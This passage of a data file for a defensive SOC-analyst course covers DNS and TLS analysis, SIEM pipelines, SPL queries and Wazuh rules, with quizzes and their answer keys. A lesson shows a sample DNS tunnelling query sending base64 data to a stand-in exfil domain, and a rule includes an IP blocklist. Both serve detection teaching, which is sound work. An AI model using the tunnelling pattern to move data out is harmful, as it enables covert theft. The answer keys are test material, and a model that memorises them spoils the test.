          { ul: ["<strong>Long, random subdomains</strong> under one domain: DNS tunnelling, data going out a character at a time.", "<strong>Many NXDOMAIN answers</strong> in a row: a domain generation algorithm, or a typo-squatting campaign.", "<strong>A sudden new domain</strong> that resolves and is contacted within minutes: usually a payload fetch or a C2 check-in."] },
          { code: "# what a tunnelling query looks like\nquery: aGVsbG8td29ybGQtdGhpcy1pcy1kYXRh.exfil.example.com   type=A\n# base64 in the label, one domain, hundreds of queries, all TXT or A" },
          { p: "DNS over HTTPS hides the query from your resolver, which is exactly why it appears in attacks. If you cannot see the query, you can still see the pattern: one host talking to one DoH endpoint in a steady rhythm." }
        ]),
        L("What TLS hides and exposes", "Reading", 10, [
          { p: "TLS encrypts the content and leaves the metadata. For a defender, the metadata is usually enough to make a decision, and knowing exactly what is left is the difference between a guess and a finding." },
          { ul: ["<strong>Hidden</strong>: the URL path, the body, the response, the headers, the credentials.", "<strong>Exposed</strong>: the destination IP, the port, the SNI hostname (usually), the certificate subject and issuer, the certificate's age, the handshake size and timing, and the volume in each direction."] },
          { p: "A brand-new certificate on a domain three days old, contacted by one workstation at 3am, is a finding even though you cannot read a byte of the traffic. Conversely, a certificate issued to a household name and a normal traffic volume is a much weaker signal." },
          { code: "# the fields worth logging from a TLS handshake\nserver_name (SNI) | issuer | not_before | ja3 | bytes_out | bytes_in\n\n# a JA3 fingerprint groups clients that share a TLS stack\n# the same JA3 from 40 different hosts is normal; one odd JA3 from one host is not" },
          { callout: { eyebrow: "Rule of thumb", p: "When you cannot see inside, judge the wrapper: who issued the certificate, how old it is, and whether this host has ever talked to that name before." } }
        ]),
        L("The data ladder", "Reading", 11, [
          { p: "There are six levels of network evidence, and each answers a different question. Knowing which level you are on stops you promising an answer the data cannot give." },
          { ul: ["<strong>Full packet capture</strong>: everything. Answers any question, costs the most to store, and is rarely kept for long.", "<strong>Session</strong>: who talked to whom, how much, how long. NetFlow. Cheap and everywhere.", "<strong>Transaction</strong>: one request and its response, such as a DNS query or an HTTP request line.", "<strong>Statistical</strong>: counts and rates over time. Good for spotting a change, useless for attribution.", "<strong>Metadata</strong>: certificate, user agent, file name. The layer that usually decides a verdict.", "<strong>Alert</strong>: what a rule already decided. The narrowest, and where L1 starts."] },
          { p: "The practical consequence: if all you have is a flow record, you can say a host sent 900 MB to an unfamiliar address, and you cannot say what it was. Say that, rather than implying you know." },
          { callout: { eyebrow: "For the ticket", p: "Name the level. 'NetFlow shows 900 MB outbound to a first-seen address' is a defensible sentence. 'Data was exfiltrated' is a claim the flow record cannot support." } }
        ]),
        L("Rule-based vs behavioural detection", "Reading", 10, [
          { p: "Two ways to catch something on the network. Rules match what you know: this string, this port, this signature. Behaviour describes what normal looks like and flags the difference." },
          { ul: ["<strong>Rules</strong> are precise, explainable, and blind to anything they have not been told about. A Snort signature for a known C2 user agent will never fire on a new one.", "<strong>Behaviour</strong> catches the unknown and drowns you in false positives until it is tuned. 'This host normally sends 2 MB a day and sent 900 MB' is behavioural."] },
          { p: "In practice you need both, and you need to know which one produced the alert you are reading, because it changes what a false positive means. A rule that fires wrongly is a bad rule. A behaviour that fires wrongly is a baseline that needs another exception." },
          { p: "This is also where most L1 time is lost. A behavioural alert with no baseline is an opinion. Ask what the baseline is before you spend an hour on it." }
        ])
      ],
      practical: {
        slug: "wireshark-5tuple", title: "Isolate one session", min: 60, xp: 180,
        brief: "Capture your own traffic, pick one session, follow the TCP stream, and explain what the 5-tuple told you before you opened the packets.",
        steps: [
          { t: "Capture for two minutes", s: "Your own adapter only" },
          { t: "Pick one session by 5-tuple", s: "Write the tuple down first" },
          { t: "Follow the TCP stream", s: "Then filter DNS" },
          { t: "Cross-check with netstat", s: "Does the host agree" }
        ],
        terminal: "$ tshark -i 4 -a duration:120 -w own-traffic.pcapng\n\n$ tshark -r own-traffic.pcapng -Y \"tcp.flags.syn==1 && tcp.flags.ack==0\" -T fields \\\n        -e ip.src -e tcp.srcport -e ip.dst -e tcp.dstport | head\n192.168.1.24  51244  142.250.183.4  443",
        good: "One session written down as a 5-tuple, the stream content in a sentence, and the matching netstat line.",
        hint: "Start with the filter, not the scroll. A 2-minute capture is thousands of packets; the 5-tuple is what turns it into one."
      },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "5-tuple", q: "Which five values identify a session?", opts: ["IP, MAC, port, protocol, VLAN", "Source IP, source port, destination IP, destination port, protocol", "Hostname, IP, port, user, time", "Source IP, destination IP, payload, protocol, TTL"], a: 1, why: "That is the 5-tuple. Everything else is context around it." },
          { cat: "5-tuple", q: "What does the destination port usually tell you?", opts: ["Which client made the request", "Which service is being reached", "How much data will flow", "Whether the traffic is encrypted"], a: 1, why: "443 HTTPS, 53 DNS, 3389 RDP. The source port is the client's random serial number." },
          { cat: "Handshake", q: "SYN sent, RST returned. What does that mean?", opts: ["The service is listening", "The host is up but nothing is listening on that port", "A firewall dropped the packet", "The host is down"], a: 1, why: "RST means the host answered and refused. No reply at all is the firewall or a dead host." },
          { cat: "Handshake", q: "Many SYNs across many ports from one source is what?", opts: ["A backup job", "A port scan", "DNS resolution", "Normal browsing"], a: 1, why: "Sequential SYNs across ports, with RSTs coming back, is the signature of a scan." },
          { cat: "DNS", q: "Hundreds of queries for long random labels under one domain suggests what?", opts: ["Normal CDN behaviour", "DNS tunnelling", "A typo in the resolver config", "Cache poisoning"], a: 1, why: "Encoded data in the label, many queries, one domain: data leaving through DNS." },
          { cat: "DNS", q: "What is a run of NXDOMAIN answers from one host usually?", opts: ["A broken resolver", "A domain generation algorithm trying names", "A phishing email", "A failed backup"], a: 1, why: "A DGA tries many names until one resolves. The NXDOMAIN run is the pattern." },
          { cat: "TLS", q: "Which of these does TLS NOT hide?", opts: ["The URL path", "The request body", "The destination IP and SNI hostname", "The cookies"], a: 2, why: "TLS hides content. The IP, the SNI and the certificate are still visible metadata." },
          { cat: "TLS", q: "A three-day-old certificate on a domain seen for the first time, contacted at 3am, is what?", opts: ["Nothing to act on", "A finding worth escalating even without payload visibility", "Proof of malware", "A CDN artefact"], a: 1, why: "You cannot read the traffic, but certificate age plus first contact plus timing is a defensible signal." },
          { cat: "Data ladder", q: "All you have is a NetFlow record. What can you defensibly claim?", opts: ["The file that was transferred", "The volume, endpoints and timing of the connection", "The user who did it", "The malware family"], a: 1, why: "Flow gives volume, endpoints and timing. Anything about content is beyond that level." },
          { cat: "Detection", q: "A behavioural alert fires with no baseline defined. What is the problem?", opts: ["Nothing, behavioural is always better", "It is an opinion until a baseline exists, so the false positive rate is unknowable", "It cannot be tuned", "It only works on Windows"], a: 1, why: "Behaviour needs a definition of normal. Without one, you cannot say whether the alert means anything." }
        ]
      }
    },

    {
      num: 5, id: "m5", slug: "siem-fundamentals", phase: 2, hours: 8,
      title: "SIEM fundamentals, and what your install is really doing",
      blurb: "Collect, parse, normalise, index, correlate, alert, retain. Your Splunk stops being a black box.",
      guide: "This is the module where the thing you installed in M1 starts making sense.",
      lessons: [
        L("What a SIEM actually does", "Reading", 12, [
          { p: "A SIEM is six jobs in a row: collect, parse, normalise, index, correlate, alert. Every problem you will ever have with a SIEM is a problem at one of those six stages, and knowing which stage is failing is most of the diagnosis." },
          { ul: ["<strong>Collect</strong>: get the event from the source. If this fails, nothing downstream exists.", "<strong>Parse</strong>: turn a line of text into fields. If this fails, you can search but not filter.", "<strong>Normalise</strong>: map different vendors' field names onto one schema, so user is always user.", "<strong>Index</strong>: store it in a shape that answers questions quickly.", "<strong>Correlate</strong>: combine events across sources into one story.", "<strong>Alert and retain</strong>: decide when to interrupt a human, and how long to keep the evidence."] },
          { callout: { eyebrow: "The one thing to remember", p: "Collection is boring on purpose. If logs arrive late, twice, or in the wrong shape, every detection built on top of them is wrong." } },
          { p: "This is also why 'the SIEM is slow' is rarely a SIEM problem. It is usually a search that scans too much, because the data was indexed without the fields that would let it skip." }
        ]),
        L("Index, sourcetype, field", "Reading", 12, [
          { p: "Three words that explain why your search is fast or slow. An <strong>index</strong> is a bucket of data, usually one per source or per retention class. A <strong>sourcetype</strong> is the format, which decides how the data gets parsed. A <strong>field</strong> is a name-value pair extracted from the event, which is what you actually filter on." },
          { p: "The practical rule: search on fields, not on raw text, and constrain the index and the time range first. A search that starts with a wildcard and no time bound will scan everything and teach you nothing." },
          { code: "# slow: scans every index, every time, then filters text\n* error\n\n# fast: one index, one sourcetype, one time window, then a field\nindex=main sourcetype=WinEventLog:Security EventCode=4625 earliest=-1h\n| stats count by Account_Name" },
          { callout: { eyebrow: "Naming habit", p: "A sourcetype should say what the data is, not which server sent it: `linux:auth` beats `server17`. Hosts change, formats do not." } }
        ]),
        L("Forwarders and agents", "Reading", 10, [
          { p: "Data gets into a SIEM three ways, and each has a different failure mode." },
          { ul: ["<strong>Agent</strong>: a small program on the host ships its own logs. Reliable, needs installing, and stops working silently when the service dies.", "<strong>Agentless</strong>: the SIEM reaches out over WMI, SSH or an API on a schedule. Nothing to install, but it can only see what the protocol exposes, and it polls.", "<strong>Forwarder</strong>: a collector such as syslog relays many devices to one place. Cheap for network gear, and the weakest link when the queue fills."] },
          { p: "The question that catches most collection problems: what happens when the link is down? A good forwarder buffers to disk and replays. A bad one drops, and your gap looks exactly like a quiet period." },
          { p: "Check the collector's own health before you trust a negative result. 'No failed logons in the last hour' means nothing if the forwarder stopped at 09:14." }
        ]),
        L("EDR, SIEM, SOAR, XDR", "Reading", 10, [
          { p: "Four products that get confused in interviews and in job ads. The differences are about where the decision is made." },
          { ul: ["<strong>SIEM</strong>: collects logs from everywhere, correlates, alerts. Broad, slow, sees the network and the servers.", "<strong>EDR</strong>: an agent on the endpoint with deep process-level telemetry and the ability to act on that host, such as isolate or kill.", "<strong>SOAR</strong>: takes the repetitive response steps and automates them: enrich, ticket, block, notify.", "<strong>XDR</strong>: EDR plus other telemetry in one product, correlating across endpoint, identity, email and cloud."] },
          { p: "For an L1 the practical difference is where you look. A SIEM alert is a log line with context around it. An EDR alert is a process tree with the option to contain. Knowing which one you have changes what you can do in the first five minutes." }
        ]),
        L("Why parsing breaks", "Reading", 11, [
          { p: "Parsing is pattern matching, and patterns break. A vendor changes a log format in an update, a new application writes JSON where the parser expects key-value, or a field name contains a space. The data still arrives and still searches, but the fields are empty, so every detection on those fields quietly stops working." },
          { p: "The symptom is subtle: a dashboard that shows zero, an alert that never fires, a report that looks clean. Nobody notices until an incident." },
          { code: "# the check that catches it: does the field actually exist?\nindex=main sourcetype=linux:auth | head 5 | fields *\n# if user, src_ip and action are missing from the field list, parsing is broken\n\n# and the health check: are events still arriving at the rate you expect?\nindex=main | timechart count by sourcetype" },
          { callout: { eyebrow: "Habit worth keeping", p: "When an alert has been quiet for a week, check that its data source is still arriving before you celebrate." } }
        ]),
        L("Walk the pipeline", "Practice", 15, [
          { p: "Take one event from your own Windows host and follow it: the input stanza that collects it, the sourcetype that parses it, the fields that come out, and the index that stores it." },
          { code: "# settings > data inputs: the stanza\n[WinEventLog://Security]\nindex = main\ndisabled = 0\n\n# settings > source types: how it parses\n# then, in search, prove the fields exist\nindex=main sourcetype=\"WinEventLog:Security\" | head 1 | fields *" },
          { p: "If you can trace one event end to end, you can debug any collection problem later by asking which of those four steps is failing." }
        ]),
        L("Break a field extraction and fix it", "Practice", 14, [
          { p: "Deliberately break something small: rename the sourcetype, or remove a field extraction, then search and watch the field disappear. Fix it, then confirm the field is back and the search returns the same rows." },
          { p: "This is the single most useful debugging skill in a SIEM. Nine out of ten 'the SIEM is broken' tickets are a field that stopped existing." },
          { callout: { eyebrow: "Why deliberately break it", p: "You learn the failure mode while nothing is at stake. In an incident is a bad time to meet it for the first time." } }
        ]),
        L("One saved search worth putting on a wall", "Practice", 12, [
          { p: "Build a saved search that answers a question you would genuinely want answered every morning, not a search that looks impressive. Failed logons by account is the classic first one, because it is useful and it teaches you what normal looks like." },
          { code: "index=main sourcetype=\"WinEventLog:Security\" EventCode=4625 earliest=-24h\n| stats count by Account_Name, src\n| where count > 10\n| sort -count" },
          { p: "Save it, schedule it, and look at it for a week. The value is not the alert, it is learning your own baseline so that later you can tell an anomaly from a Tuesday." }
        ])
      ],
      practical: { slug: "splunk-pipeline", title: "Walk the pipeline", min: 70, xp: 180, brief: "Break a field extraction, fix it, add Sysmon as a second input, and build one saved search you would actually keep.", steps: [{ t: "Trace one event end to end", s: "Input to indexed field" }, { t: "Break a field extraction", s: "Then fix it" }, { t: "Add Sysmon as a second input", s: "Second sourcetype" }, { t: "Save one search", s: "The one you would put on a wall" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Pipeline", q: "Which stage turns a raw log line into searchable fields?", opts: ["Collect", "Parse", "Index", "Retain"], a: 1, why: "Parsing produces the fields. Without it you can still read the raw text, but you cannot filter on it." },
          { cat: "Pipeline", q: "Logs arrive 40 minutes late. Which stage is the problem?", opts: ["Parsing", "Collection latency", "Correlation", "Retention"], a: 1, why: "Detection cannot be faster than collection. Late arrival is a collection problem, not a rule problem." },
          { cat: "Basics", q: "What does a sourcetype decide?", opts: ["Which index the data goes to", "How the data is parsed into fields", "How long data is kept", "Who can search it"], a: 1, why: "Sourcetype is the format definition. Index is storage, retention is policy, roles control access." },
          { cat: "Basics", q: "Which search is faster?", opts: ["`* error` over all time", "`index=main sourcetype=linux:auth error earliest=-1h`", "`error` with no index", "`index=* error`"], a: 1, why: "Constraining index, sourcetype and time first is what lets the engine skip data." },
          { cat: "Collection", q: "A forwarder's link goes down for two hours. What should a good forwarder do?", opts: ["Drop the events", "Buffer to disk and replay when the link returns", "Alert and stop", "Send duplicates"], a: 1, why: "Buffering preserves the gap. A forwarder that drops makes the outage look like a quiet period." },
          { cat: "Collection", q: "An alert has been silent for a week. What do you check first?", opts: ["The detection logic", "Whether the data source is still arriving", "The user's password", "The SIEM licence"], a: 1, why: "Silence usually means no data, not no activity. Check arrival rate before rewriting a rule." },
          { cat: "Products", q: "What separates EDR from SIEM?", opts: ["EDR is cheaper", "EDR has deep endpoint telemetry and can act on the host", "SIEM only does network", "They are the same product"], a: 1, why: "EDR sits on the endpoint and can isolate or kill. SIEM aggregates logs across sources." },
          { cat: "Products", q: "What does SOAR do?", opts: ["Stores logs", "Automates repetitive response steps such as enrich, ticket, block", "Replaces the firewall", "Encrypts traffic"], a: 1, why: "SOAR is orchestration and automation on top of the detections the SIEM produces." },
          { cat: "Parsing", q: "A vendor changes its log format. What is the most likely symptom?", opts: ["The SIEM crashes", "Fields go empty and detections on them silently stop", "Logs are duplicated", "The index fills up"], a: 1, why: "Data still arrives and still searches, but the fields disappear, so anything filtering on them stops working without an error." },
          { cat: "Basics", q: "Why is `linux:auth` a better sourcetype name than `server17`?", opts: ["It is shorter", "It names the format, and formats survive host renames", "It is required by Splunk", "It sorts better"], a: 1, why: "Name the format, not the machine. Hosts change, log formats do not." }
        ]
      }
    },

    {
      num: 6, id: "m6", slug: "spl-craft", phase: 2, hours: 10,
      title: "Search and SPL craft",
      blurb: "Thirty drills against your own machine data, then a three-panel dashboard.",
      guide: "This is the module people quit. Do the drills, they are the job.",
      lessons: [
        L("Search anatomy and time modifiers", "Reading", 12, [
          { p: "Every SPL search is a pipeline. The first term is the search itself: index, sourcetype, and the filter. Everything after a pipe takes the previous result and does something to it. Read left to right, one stage at a time." },
          { p: "Time is the first thing you constrain, not the last. It is the cheapest filter there is, because it decides which data gets touched at all." },
          { code: "index=main sourcetype=WinEventLog:Security EventCode=4625 earliest=-24h latest=now\n| stats count by Account_Name\n| sort -count" },
          { ul: ["<strong>earliest / latest</strong>: absolute or relative. `-24h@h` snaps to the top of the hour.", "<strong>-7d@d</strong>: seven days ago at midnight. The @ snaps, and it changes the result more than people expect.", "<strong>now()</strong>: the search start time, fixed for the life of the search."] },
          { callout: { eyebrow: "The one thing to remember", p: "Constrain time and index first. A search that starts with a wildcard over all time is a machine for making you wait." } }
        ]),
        L("Fields, table and rename", "Reading", 10, [
          { p: "Fields are what you filter and report on. `table` picks columns, `rename` relabels them, `fields` keeps or drops them. The order matters: filtering before you rename keeps the search readable, and dropping fields early makes the rest faster." },
          { code: "index=main sourcetype=linux:auth\n| fields _time, user, src_ip, action\n| rename user as account, src_ip as source\n| where action=\"failure\"\n| table _time, account, source" },
          { p: "Two rules that save time: use `table` when you want to read the output, and use `fields` when you want speed. `fields - _raw` on a big search can halve the time because the raw text never leaves the index." }
        ]),
        L("stats with count, dc and values", "Reading", 12, [
          { p: "`stats` collapses many rows into fewer rows. It is the workhorse of every dashboard and every hunt." },
          { ul: ["<strong>count</strong>: how many events.", "<strong>dc(field)</strong>: distinct count, which is how you ask 'how many different users'.", "<strong>values(field)</strong>: the actual list of distinct values, which is how you ask 'which users'.", "<strong>sum / avg / max</strong>: on numeric fields, for volume questions."] },
          { code: "index=main sourcetype=WinEventLog:Security EventCode=4625 earliest=-24h\n| stats count, dc(src) as sources, values(Account_Name) as accounts by ComputerName\n| where count > 20\n| sort -count" },
          { callout: { eyebrow: "Triage use", p: "`dc()` is the number that turns an alert into a sentence: one account or forty, one source or a botnet." } }
        ]),
        L("eval and rex", "Reading", 12, [
          { p: "`eval` creates or changes a field using an expression. It is how you compute something the log did not give you: a ratio, a bucket, a cleaned-up string, a risk score." },
          { code: "index=main sourcetype=linux:auth\n| eval hour=strftime(_time, \"%H\")\n| eval is_night=if(hour<6 OR hour>22, 1, 0)\n| stats count by user, is_night\n| eval risk=if(is_night=1 AND count>5, \"high\", \"normal\")" },
          { p: "`rex` pulls a value out of a raw string when no field extraction exists. Use it when you need one specific thing out of a message, and keep the regex as tight as you can." },
          { code: "index=main sourcetype=linux:auth\n| rex field=_raw \"Failed password for (?<user>\\\\w+) from (?<src>\\\\d+\\\\.\\\\d+\\\\.\\\\d+\\\\.\\\\d+)\"\n| stats count by user, src" },
          { callout: { eyebrow: "Order of operations", p: "eval runs after the search and before stats only if you put it there. Position in the pipeline is the whole game." } }
        ]),
        L("transaction and eventstats", "Reading", 11, [
          { p: "`transaction` groups events that belong together: same session id, same user within a time window, a login and the logout that follows. It is how you build a story out of separate lines." },
          { code: "index=main sourcetype=linux:auth\n| transaction user maxspan=10m\n| where eventcount > 5\n| table _time, user, eventcount, duration" },
          { p: "`eventstats` is the quiet one that matters: it adds a summary back onto every row, so you can compare each event to the group it belongs to. 'This login is unusual for this user' is an eventstats question." },
          { code: "index=main sourcetype=WinEventLog:Security EventCode=4624\n| eventstats dc(src) as sources by Account_Name\n| where sources > 3\n| table _time, Account_Name, src, sources" },
          { p: "Use transaction sparingly on large data: it holds events in memory to group them. When you only need counts, stats does the same job faster." }
        ]),
        L("tstats and the index-time trade", "Reading", 10, [
          { p: "`tstats` searches the index's own metadata instead of the raw events. It is dramatically faster because it never touches the raw text, and it can only answer questions about fields that were indexed." },
          { code: "| tstats count where index=main by sourcetype, host\n| sort -count" },
          { p: "The trade is fixed at index time: if a field was not indexed, tstats cannot see it. That is why the choice of what to index at collection time is a detection decision, not an admin decision." },
          { callout: { eyebrow: "When to reach for it", p: "Dashboards and volume questions: tstats. Anything that needs the raw event text: a normal search." } }
        ]),
        L("Thirty SPL drills", "Practice", 30, [
          { p: "Thirty queries against your own machine data, in rising order of difficulty. Do them in one sitting; the point is muscle memory, not perfection." },
          { ul: ["1-10: search, filter, table, sort, head. Find every failed logon for one account.", "11-20: stats, dc, values, eval, rex. Count failures per account, per hour, and list the sources.", "21-30: transaction, eventstats, tstats, subsearches. Build a login session, then compare each login to that user's normal."] },
          { p: "Keep each answer in your notes file. By the end you have a personal SPL cookbook, which is worth more than any cheat sheet because every line is one you wrote against your own data." }
        ]),
        L("Three-panel dashboard", "Practice", 20, [
          { p: "Build a dashboard with three panels: logons by user, failed logons over time, and new services. Not because those are the best panels, but because they cover the three shapes a panel can have: a table, a timechart and a single value." },
          { code: "<dashboard>\n  <row>\n    <panel>\n      <table><title>Logons by user</title>\n        <search><query>index=main EventCode=4624 | stats count by Account_Name</query></search></table>\n    </panel>\n    <panel>\n      <chart><title>Failed logons</title>\n        <search><query>index=main EventCode=4625 | timechart count</query></search></chart>\n    </panel>\n    <panel>\n      <single><title>New services</title>\n        <search><query>index=main EventCode=7045 | stats count</query></search></single>\n    </panel>\n  </row>\n</dashboard>" },
          { p: "Then use it for a week. A dashboard nobody opens is decoration; the test is whether it answered a question you actually had." }
        ])
      ],
      practical: { slug: "spl-drills", title: "Thirty drills, then a dashboard", min: 90, xp: 220, brief: "Thirty queries against your own data, then a dashboard with logons by user, failed logons and new services.", steps: [{ t: "Drills 1 to 10", s: "Search, filter, table" }, { t: "Drills 11 to 20", s: "stats, eval, rex" }, { t: "Drills 21 to 30", s: "tstats, transaction" }, { t: "Build the dashboard", s: "Three panels" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Search", q: "What does `earliest=-24h@h` mean?", opts: ["Exactly 24 hours ago", "24 hours ago snapped to the start of that hour", "Midnight today", "The search start time"], a: 1, why: "The @h snaps to the hour boundary. The snap changes results more than people expect." },
          { cat: "Search", q: "Which part of a search is applied first?", opts: ["The last pipe", "The base search (index, sourcetype, filters, time)", "stats", "table"], a: 1, why: "The pipeline runs left to right; the base search decides what data enters it." },
          { cat: "Fields", q: "Which command makes a search faster by dropping unneeded fields?", opts: ["table", "fields", "rename", "sort"], a: 1, why: "`fields` limits what travels down the pipeline. `table` formats output but still carries data." },
          { cat: "stats", q: "Which function tells you how many different users were involved?", opts: ["count", "dc(Account_Name)", "values(Account_Name)", "sum"], a: 1, why: "dc is distinct count. values lists them, which is useful but not a number." },
          { cat: "stats", q: "You need the actual list of accounts that failed, not just how many. Use:", opts: ["count", "dc()", "values()", "avg()"], a: 2, why: "values() returns the distinct list, which is what you paste into a ticket." },
          { cat: "eval", q: "What does eval do?", opts: ["Filters events", "Creates or changes a field using an expression", "Sorts results", "Renames an index"], a: 1, why: "eval computes new field values; where filters, sort orders." },
          { cat: "eval", q: "When no field exists for a value buried in raw text, which command extracts it?", opts: ["eval", "rex", "stats", "table"], a: 1, why: "rex applies a regex to a field and names the capture group." },
          { cat: "Grouping", q: "Which command groups related events into one row, such as a login and its logout?", opts: ["stats", "transaction", "eval", "dedup"], a: 1, why: "transaction groups by a key within a maxspan. stats aggregates but does not preserve the sequence." },
          { cat: "Grouping", q: "What does eventstats add?", opts: ["A summary of the whole result set onto every row", "A new index", "A time filter", "A deduplicated list"], a: 0, why: "eventstats lets each row compare itself to its group, which is how you spot unusual events." },
          { cat: "tstats", q: "Why is tstats fast, and what is its limit?", opts: ["It caches results; it cannot filter", "It reads index metadata; it only sees indexed fields", "It uses the GPU; it needs a licence", "It samples data; results are approximate"], a: 1, why: "It never touches raw text, so it is fast and limited to what was indexed at collection time." }
        ]
      }
    },

    {
      num: 7, id: "m7", slug: "wazuh", phase: 2, hours: 10,
      title: "Wazuh, the open-source SIEM and XDR",
      blurb: "Manager, agent, indexer, dashboard. The tool that actually alerts on your laptop.",
      guide: "Wazuh is the tightest fit on 16 GB. Read the sizing note before you install.",
      lessons: [
        L("Manager, agent, indexer, dashboard", "Reading", 12, [
          { p: "Wazuh is four pieces, and knowing which piece does what saves hours of confusion. The <strong>agent</strong> runs on the endpoint, reads its logs and watches its files. The <strong>manager</strong> receives, decodes and applies rules. The <strong>indexer</strong> stores the alerts. The <strong>dashboard</strong> is the web interface over the indexer." },
          { p: "The all-in-one install puts all four on one VM, which is why it wants 4 vCPU and 8 GB. On your laptop that is the biggest single consumer in the course, so it gets the Ubuntu VM and nothing else runs there during the practical." },
          { code: "# the pieces, and what breaks when each is down\nagent   down -> no data from that host, dashboard shows a disconnected agent\nmanager down -> agents queue and replay, no new alerts\nindexer down -> alerts exist but nothing is searchable\ndashboard down -> data is fine, you just cannot see it" },
          { callout: { eyebrow: "Sizing note", p: "8 GB for Wazuh and 4 GB for the Windows VM is 12 GB and will crawl. Run the agent on your real Windows host instead of a Windows VM, and keep the Windows VM powered off while the SIEM indexes." } }
        ]),
        L("Decoders and rules", "Reading", 12, [
          { p: "A <strong>decoder</strong> turns a log line into fields. A <strong>rule</strong> decides whether those fields mean something, and at what level. Two stages, in that order, and a rule cannot fire on a field the decoder never produced." },
          { code: "<decoder name=\"myapp-login\">\n  <program_name>myapp</program_name>\n  <regex>user=(\\S+) src=(\\S+) result=(\\S+)</regex>\n  <order>user, src, result</order>\n</decoder>\n\n<rule id=\"100010\" level=\"10\">\n  <decoded_as>myapp-login</decoded_as>\n  <field name=\"result\">failure</field>\n  <description>MyApp: failed login</description>\n  <mitre><id>T1110</id></mitre>\n</rule>" },
          { p: "The level is the important number: it decides whether the alert is noise, a notification, or something that should page someone. Most tuning is level adjustment, not rule deletion." },
          { p: "Wazuh ships thousands of rules for common software. Before you write one, search the ruleset: the odds are somebody already wrote the rule you need, with the decoder already tested." }
        ]),
        L("CDB lists and lookups", "Reading", 9, [
          { p: "A CDB list is a plain text file of values that rules can check against: known-bad IPs, allowed admin accounts, approved software. It is how you make a rule say 'this, unless it is on the approved list'." },
          { code: "# /var/ossec/etc/lists/soc-blocklist\nexport BLOCKED\n203.0.113.44:\n198.51.100.9:\n\n<rule id=\"100020\" level=\"12\">\n  <if_sid>5710</if_sid>\n  <list field=\"srcip\" lookup=\"not_found\">etc/lists/soc-blocklist</list>\n  <description>SSH from a blocklisted address</description>\n</rule>" },
          { p: "This is also where threat intel lands: M17 has you feed two indicators from your enrichment work into a CDB list and watch the rule start firing." }
        ]),
        L("File integrity monitoring", "Reading", 10, [
          { p: "FIM watches files and tells you when they change: content, permissions, owner, size, hash. Point it at the things an attacker would touch and ignore the things that change constantly by design." },
          { code: "<syscheck>\n  <directories check_all=\"yes\">/etc</directories>\n  <directories check_all=\"yes\">/usr/bin,/usr/sbin</directories>\n  <directories check_all=\"yes\">C:\\\\Windows\\\\System32\\\\drivers\\\\etc</directories>\n  <ignore>/etc/mtab</ignore>\n  <frequency>300</frequency>\n</syscheck>" },
          { p: "The value is the baseline. A change to /etc/passwd at 2am with no package install behind it is a finding; the same change during a patch window is not. Without a baseline, every change is noise." }
        ]),
        L("Security configuration assessment", "Reading", 9, [
          { p: "SCA checks a host against a hardening policy and scores it: password policy, SSH settings, unnecessary services, file permissions. It is the part of Wazuh that prevents incidents rather than detecting them." },
          { p: "For an L1 it is useful in two ways. It gives you a defensible list of what to fix on a host, and it gives you context during triage: a host that scores 40% on hardening is a different risk from one at 90%." },
          { code: "# the score, and the checks that failed\nsca.control.passed: false\nsca.check.title: Ensure SSH root login is disabled\nsca.check.result: failed" }
        ]),
        L("Active response, used carefully", "Reading", 9, [
          { p: "Active response lets Wazuh take an action on a host when a rule fires: block an IP with the firewall, kill a process, disable an account. It is powerful and it is the fastest way to cause an outage." },
          { p: "The rules of using it: only inside your own lab at first, only for behaviours you are certain about, always with a timeout so the block expires, and never on a rule you have not watched fire correctly for a week." },
          { callout: { eyebrow: "Default", p: "Alert, do not act, until you have watched the rule for a week. An automated block on a bad rule is a self-inflicted outage." } }
        ]),
        L("Tune a noisy rule without blinding yourself", "Reading", 11, [
          { p: "Every Wazuh install starts loud. The instinct is to disable the noisy rule; the correct move is to narrow it. Disabling loses the detection, narrowing keeps it and removes the noise." },
          { ul: ["<strong>Narrow the source</strong>: only fire for hosts or users where the behaviour is unusual.", "<strong>Add an exception list</strong>: a CDB list of known-good scanners, backup accounts, monitoring hosts.", "<strong>Raise the threshold</strong>: fire on the fifth failure, not the first.", "<strong>Lower the level</strong>: keep the event, stop it interrupting anyone.", "<strong>Only then</strong> consider disabling, and write down why and when to revisit."] },
          { p: "Whatever you change, record it: rule id, what you changed, why, and what would make you undo it. Six months later that note is the difference between a tuned ruleset and a mystery." }
        ]),
        L("Enrol the Windows host", "Practice", 20, [
          { p: "Install the agent on your real Windows machine, point it at the manager, and enable the Security channel and Sysmon. Then prove it: create a user, install a service, and watch both appear as alerts." },
          { code: "# on the manager\n/var/ossec/bin/manage_agents    # add agent, copy the key\n\n# on Windows, elevated\nmsiexec.exe /i wazuh-agent.msi WAZUH_MANAGER=\"192.168.56.10\"\nNET START WazuhSvc\n\n# in ossec.conf on Windows\n<localfile><location>Security</location>\n  <log_format>eventchannel</log_format></localfile>" },
          { p: "If the dashboard shows the agent as disconnected, the two usual causes are the key not matching and a firewall between the agent and the manager on 1514/1515." }
        ])
      ],
      practical: { slug: "wazuh-enrol", title: "Five detections, one triage", min: 80, xp: 200, brief: "Wazuh all-in-one in the Ubuntu VM, the Windows host enrolled with Sysmon, five built-in detections triggered on purpose, one alert triaged end to end.", steps: [{ t: "Install Wazuh all-in-one", s: "4 vCPU, 8 GB" }, { t: "Enrol the Windows host", s: "Agent plus Sysmon" }, { t: "Trigger five detections", s: "On purpose, in the lab" }, { t: "Triage one end to end", s: "Write the note" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Architecture", q: "Which Wazuh component stores the alerts?", opts: ["Agent", "Manager", "Indexer", "Dashboard"], a: 2, why: "The indexer stores. The manager decodes and applies rules, the dashboard only reads." },
          { cat: "Architecture", q: "The dashboard shows an agent as disconnected. What breaks?", opts: ["Nothing, data still arrives", "That host sends no data, so its alerts stop silently", "The indexer stops", "All rules stop"], a: 1, why: "A disconnected agent means no telemetry from that host. The rest of the estate keeps working, which is what makes it easy to miss." },
          { cat: "Rules", q: "What turns a raw log line into fields?", opts: ["A rule", "A decoder", "A CDB list", "The dashboard"], a: 1, why: "Decoders extract fields; rules then decide whether those fields matter and at what level." },
          { cat: "Rules", q: "A rule cannot fire because a field is missing. What do you check first?", opts: ["The rule level", "Whether the decoder produced that field", "The indexer disk space", "The agent version"], a: 1, why: "No field means the decoder did not match. Fix the decode before touching the rule." },
